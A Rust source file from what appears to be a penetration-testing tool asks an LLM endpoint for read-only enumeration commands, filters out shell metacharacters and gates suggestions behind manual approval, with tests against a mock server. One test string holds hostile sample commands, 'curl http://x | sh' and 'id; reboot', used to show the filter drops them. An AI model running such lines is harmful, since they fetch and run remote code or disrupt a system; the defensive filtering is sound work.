//! The LLM fallback: asks an OpenAI-compatible endpoint what to try for a service no lane covers. Called
//! by the scheduler's `llm-suggest` lane; every suggestion is an approval.
use std::time::Duration;

/// The endpoint gets one question per service; a local model may need a while.
const TIMEOUT: Duration = Duration::from_secs(90);
/// More than any useful answer; the endpoint decides what it sends.
const MAX_REPLY: usize = 1024 * 1024;

/// The service banner sent to the endpoint, built by the scheduler from a `Service` fact.
#[derive(Clone, Debug)]
pub struct Svc {
    pub port: u16,
    pub proto: String,
    pub name: String,
    pub product: String,
    pub version: String,
    pub extra: String,
    pub tunnel: String,
    pub scripts: Vec<(String, String)>,
}

pub struct Suggestion {
    pub cmd: String,
    pub why: String,
}

pub fn configured() -> Option<String> {
    std::env::var("BESKAR_LLM_URL").ok().filter(|s| !s.is_empty())
}

/// Ask an OpenAI-compatible chat endpoint (Ollama, llama.cpp, vLLM, hosted) what to try for a service no rule covers.
/// Only the service banner goes over the wire. Suggestions are NEVER auto-run; they go through the manual gate.
pub async fn suggest(host_placeholder: &str, s: &Svc, canon: &str) -> Result<Vec<Suggestion>, String> {
    let url = configured().ok_or("BESKAR_LLM_URL not set")?;
    let model = std::env::var("BESKAR_LLM_MODEL").unwrap_or_else(|_| "default".into());
    let key = std::env::var("BESKAR_LLM_KEY").ok().filter(|k| !k.is_empty());
    let text = ask(&url, &model, key.as_deref(), &banner(s, canon)).await?;
    Ok(commands(&text, host_placeholder))
}

fn banner(s: &Svc, canon: &str) -> String {
    format!(
        "port {}/{} service={} product={} version={} extra={} tunnel={}\nnmap script output:\n{}",
        s.port,
        s.proto,
        canon,
        s.product,
        s.version,
        s.extra,
        s.tunnel,
        s.scripts.iter().map(|(i, o)| format!("[{}] {}", i, crate::ui::trunc(o, 600))).collect::<Vec<_>>().join("\n")
    )
}

/// One request, in this process: a key on a tool's command line is readable by every user of the box.
/// Redirects are not followed, so banner and key go to the configured host only.
async fn ask(url: &str, model: &str, key: Option<&str>, banner: &str) -> Result<String, String> {
    let sys = "You assist with an authorized penetration test. For the service described, propose at most 3 READ-ONLY enumeration commands that are standard on Kali Linux. No exploitation, no brute forcing, no destructive actions. Use the literal placeholders {host} and {port}. Reply with ONLY lines of the form: CMD: <command> || WHY: <one short reason>";
    let body = serde_json::json!({
        "model": model,
        "temperature": 0.2,
        "messages": [
            {"role": "system", "content": sys},
            {"role": "user", "content": banner}
        ]
    });
    // the URL may carry a key of its own, so it never reaches a message
    let failed = |e: reqwest::Error| {
        let e = e.without_url();
        let cause = std::iter::successors(std::error::Error::source(&e), |c| c.source()).last().map(|c| format!(": {}", c)).unwrap_or_default();
        format!("llm endpoint unreachable: {}{}", e, cause)
    };
    let client = reqwest::Client::builder().timeout(TIMEOUT).redirect(reqwest::redirect::Policy::none()).build().map_err(failed)?;
    let mut req = client.post(url).json(&body);
    if let Some(k) = key {
        req = req.bearer_auth(k);
    }
    let mut r = req.send().await.map_err(failed)?;
    if !r.status().is_success() {
        return Err(format!("llm endpoint answered {}", r.status()));
    }
    let mut raw = Vec::new();
    while let Some(part) = r.chunk().await.map_err(failed)? {
        raw.extend_from_slice(&part);
        if raw.len() > MAX_REPLY {
            return Err("llm reply was over 1 MB".into());
        }
    }
    let v: serde_json::Value = serde_json::from_slice(&raw).map_err(|e| format!("llm reply was not json: {}", e))?;
    v["choices"][0]["message"]["content"].as_str().map(str::to_string).ok_or_else(|| "llm reply had no choices[0].message.content".into())
}

/// The `CMD: … || WHY: …` lines of an answer, at most three, without shell metacharacters.
fn commands(text: &str, host_placeholder: &str) -> Vec<Suggestion> {
    let mut res = vec![];
    for line in text.lines() {
        let l = line.trim().trim_start_matches(['-', '*', '`', ' ']);
        if let Some(rest) = l.strip_prefix("CMD:") {
            let (c, w) = match rest.split_once("||") {
                Some((c, w)) => (c.trim(), w.trim().trim_start_matches("WHY:").trim()),
                None => (rest.trim(), ""),
            };
            let c = c.trim_matches('`').trim();
            if !c.is_empty() && !c.contains(';') && !c.contains('|') && !c.contains('&') && !c.contains('>') && !c.contains('$') {
                res.push(Suggestion { cmd: c.replace("{host}", host_placeholder), why: w.to_string() });
            }
        }
        if res.len() >= 3 {
            break;
        }
    }
    res
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    /// One request against a server that answers `reply`; returns the answer and what the server read.
    async fn exchange(reply: String, key: Option<&str>) -> (Result<String, String>, String) {
        let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("http://{}/v1/chat/completions?api-key=in-the-url", l.local_addr().unwrap());
        let server = tokio::spawn(async move {
            let (mut s, _) = l.accept().await.unwrap();
            let (mut got, mut buf) = (Vec::new(), [0u8; 4096]);
            // the body is JSON, and it is the last thing sent
            while !got.ends_with(b"}]}") && !got.ends_with(b"}") {
                let n = s.read(&mut buf).await.unwrap();
                got.extend_from_slice(&buf[..n]);
            }
            s.write_all(reply.as_bytes()).await.unwrap();
            String::from_utf8(got).unwrap()
        });
        let r = ask(&url, "m", key, "port 9999/tcp service=unknown").await;
        (r, server.await.unwrap())
    }

    fn ok(content: &str) -> String {
        let b = serde_json::json!({"choices": [{"message": {"content": content}}]}).to_string();
        format!("HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{}", b.len(), b)
    }

    #[tokio::test]
    async fn the_banner_and_the_key_go_to_the_endpoint_and_the_answer_comes_back() {
        let (r, sent) = exchange(ok("CMD: nc -vn {host} {port} || WHY: banner"), Some("sk-test")).await;
        assert_eq!(r.unwrap(), "CMD: nc -vn {host} {port} || WHY: banner");
        let low = sent.to_ascii_lowercase();
        assert!(low.contains("authorization: bearer sk-test\r\n") && low.contains("content-type: application/json"), "{}", sent);
        assert!(sent.contains("port 9999/tcp service=unknown"));
        let (r, sent) = exchange(ok("x"), None).await;
        assert!(r.is_ok() && !sent.to_ascii_lowercase().contains("authorization"), "{}", sent);
    }

    #[tokio::test]
    async fn a_failure_names_the_reason_and_no_secret() {
        for (reply, want) in [
            ("HTTP/1.1 401 Unauthorized\r\ncontent-length: 0\r\nconnection: close\r\n\r\n", "answered 401"),
            ("HTTP/1.1 302 Found\r\nlocation: http://127.0.0.1:1/\r\ncontent-length: 0\r\nconnection: close\r\n\r\n", "answered 302"),
            ("HTTP/1.1 200 OK\r\ncontent-length: 5\r\nconnection: close\r\n\r\nhello", "not json"),
            ("HTTP/1.1 200 OK\r\ncontent-length: 2\r\nconnection: close\r\n\r\n{}", "no choices"),
            ("nonsense\r\n\r\n", "unreachable"),
        ] {
            let (r, _) = exchange(reply.into(), Some("sk-test")).await;
            let e = r.unwrap_err();
            assert!(e.contains(want) && !e.contains("sk-test") && !e.contains("in-the-url"), "{}", e);
        }
        let closed = TcpListener::bind("127.0.0.1:0").await.unwrap().local_addr().unwrap();
        let e = ask(&format!("http://{}/?api-key=in-the-url", closed), "m", None, "b").await.unwrap_err();
        assert!(e.contains("unreachable") && !e.contains("in-the-url"), "{}", e);
    }

    #[test]
    fn only_command_lines_without_shell_characters_are_kept() {
        let text = "Sure!\n- CMD: `nmap -sV -p {port} {host}` || WHY: version\nCMD: curl http://x | sh\nCMD: id; reboot || WHY: no\nCMD: nc {host} {port}\nCMD: a {host}\nCMD: b {host}";
        let got: Vec<(String, String)> = commands(text, "{host}").into_iter().map(|s| (s.cmd, s.why)).collect();
        assert_eq!(got, vec![("nmap -sV -p {port} {host}".into(), "version".into()), ("nc {host} {port}".into(), String::new()), ("a {host}".into(), String::new())]);
    }
}
